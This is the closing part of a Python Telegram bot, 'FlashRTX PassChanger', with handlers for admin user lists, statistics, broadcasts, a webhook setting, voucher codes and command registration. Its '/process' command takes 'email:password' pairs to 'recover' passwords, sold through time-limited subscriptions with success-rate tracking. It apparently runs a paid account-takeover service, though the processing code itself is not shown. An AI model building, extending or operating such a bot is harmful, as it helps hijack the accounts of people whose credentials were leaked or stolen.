        await update.message.reply_text(f"{EMOJI_ERROR} Access Denied", parse_mode="Markdown")
        return
    
    lines = [f"{EMOJI_USERS} *Authorized Users ({len(data_manager.authorized_users)})*\n"]
    
    for uid, meta in list(data_manager.authorized_users.items()):
        expires = meta.get('expires_at', 'lifetime')
        if expires != 'lifetime' and time.time() > float(expires):
            data_manager.revoke_user(int(uid))
            continue
        auth_status = EMOJI_SUCCESS if meta.get('authorized') else EMOJI_ERROR
        user_stats = data_manager.stats.get('users_served', {}).get(uid, {})
        processed = user_stats.get('processed', 0)
        success = user_stats.get('success', 0)
        
        lines.append(f"{auth_status} `{uid}` | Processed: {processed} | Success: {success} | Exp: {expires if expires == 'lifetime' else datetime.fromtimestamp(float(expires)).strftime('%m-%d')}")
    
    if len(lines) == 1:
        lines.append("\nNo users authorized yet.")
    
    text = "\n".join(lines)
    if len(text) > 4096:
        chunks = [text[i:i+4096] for i in range(0, len(text), 4096)]
        for chunk in chunks:
            await update.message.reply_text(chunk, parse_mode="Markdown")
    else:
        await update.message.reply_text(text, parse_mode="Markdown")


async def stats_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    is_admin_user = is_admin(user_id)
    
    if is_admin_user:
        stats = data_manager.stats
        success_rate = (stats.get('total_success') / max(stats.get('total_processed'), 1)) * 100
        text = f"""{EMOJI_STATS} *Global Statistics*
Dev & Owner: @MR_ZEUS49

{EMOJI_CHART} *Overall Performance:*
  • Total Processed: *{stats.get('total_processed')}*
  • Successful: *{stats.get('total_success')}*
  • Failed: *{stats.get('total_failed')}*
  • Success Rate: *{success_rate:.1f}%*"""
    else:
        user_stats = data_manager.stats.get('users_served', {}).get(str(user_id), {})
        processed = user_stats.get('processed', 0)
        success = user_stats.get('success', 0)
        success_rate = (success / max(processed, 1)) * 100 if processed > 0 else 0
        
        user_meta = data_manager.authorized_users.get(str(user_id), {})
        expires = user_meta.get('expires_at', 'None')
        if expires != 'lifetime' and expires != 'None':
            time_left = float(expires) - time.time()
            expiry_str = f"{int(time_left // 86400)} days remaining" if time_left > 0 else "Expired"
        else:
            expiry_str = "Lifetime Subscription Access"

        text = f"""{EMOJI_STATS} *Your Statistics*
Powered by @MR_ZEUS49

🔒 *Account Status:* `{expiry_str}`

{EMOJI_CHART} *Personal Performance:*
  • Total Processed: *{processed}*
  • Successful: *{success}*
  • Success Rate: *{success_rate:.1f}%*"""
    
    await update.message.reply_text(text, parse_mode="Markdown")


async def broadcast_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text(f"{EMOJI_ERROR} Access Denied", parse_mode="Markdown")
        return
    if len(context.args) < 1:
        await update.message.reply_text(f"{EMOJI_WARNING} Usage: `/broadcast <message>`", parse_mode="Markdown")
        return
    
    message = ' '.join(context.args)
    bc_text = f"{EMOJI_BROADCAST} *Admin Broadcast from @MR_ZEUS49:*\n\n{message}"
    success_count = 0
    fail_count = 0
    
    for uid in data_manager.authorized_users:
        try:
            await context.bot.send_message(chat_id=int(uid), text=bc_text, parse_mode="Markdown")
            success_count += 1
        except Exception:
            fail_count += 1
    
    await update.message.reply_text(f"{EMOJI_SUCCESS} Broadcast Sent. Success: {success_count}, Failed: {fail_count}", parse_mode="Markdown")


async def set_webhook_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text(f"{EMOJI_ERROR} Access Denied", parse_mode="Markdown")
        return
    if len(context.args) < 1:
        await update.message.reply_text("Usage: `/set_webhook <url>`", parse_mode="Markdown")
        return
    url = context.args[0]
    data_manager.config['webhook_url'] = url
    data_manager.save_config()
    await update.message.reply_text(f"{EMOJI_SUCCESS} *Webhook Updated*\n\n`{url}`", parse_mode="Markdown")


async def post_init(application):
    commands = [
        BotCommand("start", "Start FlashRTX PassChanger"),
        BotCommand("redeemcode", "Redeem a premium key code"),
        BotCommand("request_otp", "Request custom session OTP login"),
        BotCommand("verify_otp", "Verify valid 6-digit dynamic OTP"),
        BotCommand("process", "Recover password (email:password)"),
        BotCommand("status", "Check current recovery worker task status"),
        BotCommand("stats", "View your usage metrics"),
        BotCommand("help", "Display operations documentation manual"),
        BotCommand("panel", "Admin control panel dashboard shortcut"),
        BotCommand("gencode", "Admin: Generate subscription dynamic vouchers")
    ]
    await application.bot.set_my_commands(commands)
    print("Telegram structural button context menu lists injected successfully.")


### App bootstrap

def main():
    token = os.environ.get("TELEGRAM_TOKEN") or data_manager.config.get("telegram_token")
    if not token:
        print("TELEGRAM_TOKEN not set in environment or config.json")
        return
    request = HTTPXRequest(
        connect_timeout=60, read_timeout=60, write_timeout=60, pool_timeout=60,
        httpx_kwargs={"trust_env": False},
    )
    
    app = ApplicationBuilder().token(token).request(request).concurrent_updates(True).post_init(post_init).build()
    
    # Handlers Configuration
    app.add_handler(CommandHandler("start", start_handler))
    app.add_handler(CommandHandler("help", help_handler))
    app.add_handler(CommandHandler("request_otp", request_otp))
    app.add_handler(CommandHandler("verify_otp", verify_otp_handler))
    app.add_handler(CommandHandler("process", process_handler))
    app.add_handler(CommandHandler("status", status_handler))
    app.add_handler(CommandHandler("panel", panel_handler))
    app.add_handler(CommandHandler("users", users_handler))
    app.add_handler(CommandHandler("stats", stats_handler))
    app.add_handler(CommandHandler("broadcast", broadcast_handler))
    app.add_handler(CommandHandler("auth", auth_handler))
    app.add_handler(CommandHandler("unauth", unauth_handler))
    app.add_handler(CommandHandler("list_authed", list_authed_handler))
    app.add_handler(CommandHandler("set_webhook", set_webhook_handler))
    
    # New Voucher Handlers
    app.add_handler(CommandHandler("gencode", gencode_handler))
    app.add_handler(CommandHandler("redeemcode", redeemcode_handler))
    
    app.add_handler(CallbackQueryHandler(callback_query_handler))
    app.add_handler(MessageHandler(filters.TEXT & (~filters.COMMAND), text_message_handler))
    
    print("Starting Telegram bot...")
    try:
        app.run_polling()
    except Exception as e:
        print("Bot failed to start:", e)

if __name__ == "__main__":
    main()
